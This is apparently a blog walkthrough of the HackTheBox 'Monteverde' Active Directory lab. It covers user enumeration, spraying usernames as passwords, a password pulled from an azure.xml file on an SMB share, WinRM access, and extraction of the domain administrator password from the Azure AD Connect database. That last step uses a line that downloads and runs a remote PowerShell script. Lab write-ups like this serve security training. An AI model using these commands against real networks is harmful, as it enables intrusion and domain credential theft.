---
title: "Hackthebox Monteverde Walkthrough"
description: "Hackthebox Monteverde Walkthrough"
date: 2026-12-11 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Monteverde,Walkthrough,Windows]
image :
    path : /assets/img/monteverde/banner.png
---

- Monteverde is a Windows Medium Level Machine and an Active Directory box . i enumerate the domain users over rpc , then spray the usernames as passwords and find SABatchJobs reuses its own name . that gets me into an smb share where mhope has an azure.xml credential file . mhope is an Azure Admin so the box is running Azure AD Connect , and i extract the synced on prem administrator password from the ADSync database to own the domain .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Monterverde]
└─$ nmap -sC -sV -p- 10.129.228.111 --min-rate=5000 -oN monterverde.nmap
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: MEGABANK.LOCAL)
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
```

- this is a domain controller for `MEGABANK.LOCAL` . enum4linux gave me the full list of domain users .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Monterverde]
└─$ enum4linux -a 10.129.228.111
Account: AAD_987d7f2f57d2
Account: dgalanos
Account: mhope
Account: roleary
Account: SABatchJobs
Account: smorgan
Account: svc-ata
Account: svc-bexec
Account: svc-netapp
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i asreproasted first but nobody had preauth disabled , so i sprayed the usernames as passwords and SABatchJobs reused its own name .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Monterverde]
└─$ nxc ldap 10.129.228.111 -u user.txt -p user.txt --users
LDAP        10.129.228.111  389    MONTEVERDE       [+] MEGABANK.LOCAL\SABatchJobs:SABatchJobs
```

- with those creds i enumerated the shares and found a users$ share , inside mhope folder there was an azure.xml .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Monterverde]
└─$ smbmap -H 10.129.228.111 -u SABatchJobs -p SABatchJobs
	users$                                            	READ ONLY
```

```
smb: \mhope\> mget azure.xml
```

- the xml held mhope password in a PSCredential object .

```
<S N="Password">4n0therD4y@n0th3r$</S>
```

- i confirmed the password worked for mhope and that she is a member of Remote Management Users so i got a winrm shell and the user flag .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Monterverde]
└─$ evil-winrm -i MONTEVERDE.MEGABANK.LOCAL -u mhope -p '4n0therD4y@n0th3r$'
*Evil-WinRM* PS C:\Users\mhope\Documents> whoami
megabank\mhope
*Evil-WinRM* PS C:\Users\mhope\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- mhope is in the Azure Admins group and the box has the Microsoft Azure AD Sync service installed .

![](/assets/img/monteverde/20260108154055.png)

![](/assets/img/monteverde/20260108154322.png)

```
*Evil-WinRM* PS C:\Program Files> Get-Service AdSync
Running  AdSync             Microsoft Azure AD Sync
```

- Azure AD Connect stores the credentials of the account that syncs on prem passwords to the cloud , and that account can read the domain administrator password . i tried a few public PoCs and the one that worked for me extracts it straight from the ADSync database .

`https://github.com/CloudyKhan/Azure-AD-Connect-Credential-Extractor`

```
*Evil-WinRM* PS C:\Users\mhope\Documents> iex(new-object net.webclient).downloadstring('http://10.10.14.61:8000/decrypt.ps1')
Connection successful!
Domain: MEGABANK.LOCAL
Username: administrator
Password: d0m@in4dminyeah!
```

- with the administrator password i logged in and read the root flag .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Monterverde]
└─$ evil-winrm -i 10.129.228.111 -u Administrator -p 'd0m@in4dminyeah!'
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
